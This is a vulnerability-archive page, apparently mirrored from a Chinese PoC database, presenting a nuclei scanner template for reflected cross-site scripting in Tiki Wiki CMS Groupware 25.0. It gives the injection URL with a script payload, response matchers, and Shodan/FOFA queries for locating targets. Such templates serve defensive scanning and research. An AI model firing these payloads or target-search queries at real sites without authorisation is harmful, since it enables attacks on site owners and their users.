---
title: 'tikiwiki-xss: Tiki Wiki CMS Groupware v25.0 - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: tiki
product: tikiwiki
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tikiwiki-xss.yaml
biupoc_url: https://poc.biu.life/ti/jbQX3s4aeSy67EHtoW7-7PGUpWuI9h9ZKSeWRmWeRaEHYjcCm-Trffvd1MZyopJbHv6vjXgmqtLmYRqLbZ52jIvDpIxWN0XrBc0KUwxwIPH7frU0fg
references:
- https://s4e.io/tools/tikiwiki-cms-groupware-cross-site-scripting-scanner
- https://karmainsecurity.com/KIS-2023-01
- https://www.invicti.com/web-applications-advisories/critical-xss-vulnerabilities-in-tiki-wiki-cms
- https://www.sentinelone.com/vulnerability-database/cve-2024-46879/
- https://pentest-tools.com/vulnerabilities-exploits/tiki-wiki-cms-groupware-2112-220-248-250-272-280-283-code-injection-vulnerability_27022
- https://cxsecurity.com/cveproduct/12229/15781/tikiwiki_cms_2f_groupware/
- https://nvd.nist.gov/vuln/detail/CVE-2025-34111
- https://app.opencve.io/cve/?product=tikiwiki_cms%5C%2Fgroupware&vendor=tiki
- https://www.incibe.es/en/incibe-cert/notices/seguridad/cross-site-scripting-xss-flaws-found-tiki-wiki-cms-software
- https://dl.packetstormsecurity.net/1009-exploits/tikiwiki52-xss.txt
---

# tikiwiki-xss: Tiki Wiki CMS Groupware v25.0 - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jbQX3s4aeSy67EHtoW7-7PGUpWuI9h9ZKSeWRmWeRaEHYjcCm-Trffvd1MZyopJbHv6vjXgmqtLmYRqLbZ52jIvDpIxWN0XrBc0KUwxwIPH7frU0fg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：tikiwiki
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tiki Wiki CMS Groupware version 25.0 suffers from a cross site scripting vulnerability.

## PoC

```yaml
id: tikiwiki-xss

info:
  name: Tiki Wiki CMS Groupware v25.0 - Cross Site Scripting
  author: arafatansari
  severity: medium
  description: |
    Tiki Wiki CMS Groupware version 25.0 suffers from a cross site scripting vulnerability.
  reference:
    - https://packetstormsecurity.com/files/170446/Tiki-Wiki-CMS-Groupware-25.0-Cross-Site-Scripting.html
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.html:"tiki wiki"
    product: tikiwiki_cms\/groupware
    vendor: tiki
    fofa-query: body="tiki wiki"
  tags: edb,xss,tikiwiki,packetstorm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/tiki/tiki-ajax_services.php?controller=comment&action=list&type=wiki+page&objectId=<script>alert(document.domain)</script>"
      - "{{BaseURL}}/tiki-ajax_services.php?controller=comment&action=list&type=wiki+page&objectId=<script>alert(document.domain)</script>"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<script>alert(document.domain)</script>'
          - 'Tiki Wiki CMS'
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 403
# digest: 4b0a00483046022100f03064a00be782642e014eea2d381a0684cc2fa02ec6b130df98da55cb4ccbe302210082652d86a5f7104e528b90512d0aedf9c1fdea01280414fe326cc2085d5826dd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tikiwiki-xss-tiki-wiki-cms-groupware-v25-0-cross-site-scripting.yaml`](../../pocs/2025/2025_tikiwiki-xss-tiki-wiki-cms-groupware-v25-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tikiwiki-xss.yaml
- https://s4e.io/tools/tikiwiki-cms-groupware-cross-site-scripting-scanner
- https://karmainsecurity.com/KIS-2023-01
- https://www.invicti.com/web-applications-advisories/critical-xss-vulnerabilities-in-tiki-wiki-cms
- https://www.sentinelone.com/vulnerability-database/cve-2024-46879/
- https://pentest-tools.com/vulnerabilities-exploits/tiki-wiki-cms-groupware-2112-220-248-250-272-280-283-code-injection-vulnerability_27022
- https://cxsecurity.com/cveproduct/12229/15781/tikiwiki_cms_2f_groupware/
- https://nvd.nist.gov/vuln/detail/CVE-2025-34111
- https://app.opencve.io/cve/?product=tikiwiki_cms%5C%2Fgroupware&vendor=tiki
- https://www.incibe.es/en/incibe-cert/notices/seguridad/cross-site-scripting-xss-flaws-found-tiki-wiki-cms-software
- https://dl.packetstormsecurity.net/1009-exploits/tikiwiki52-xss.txt
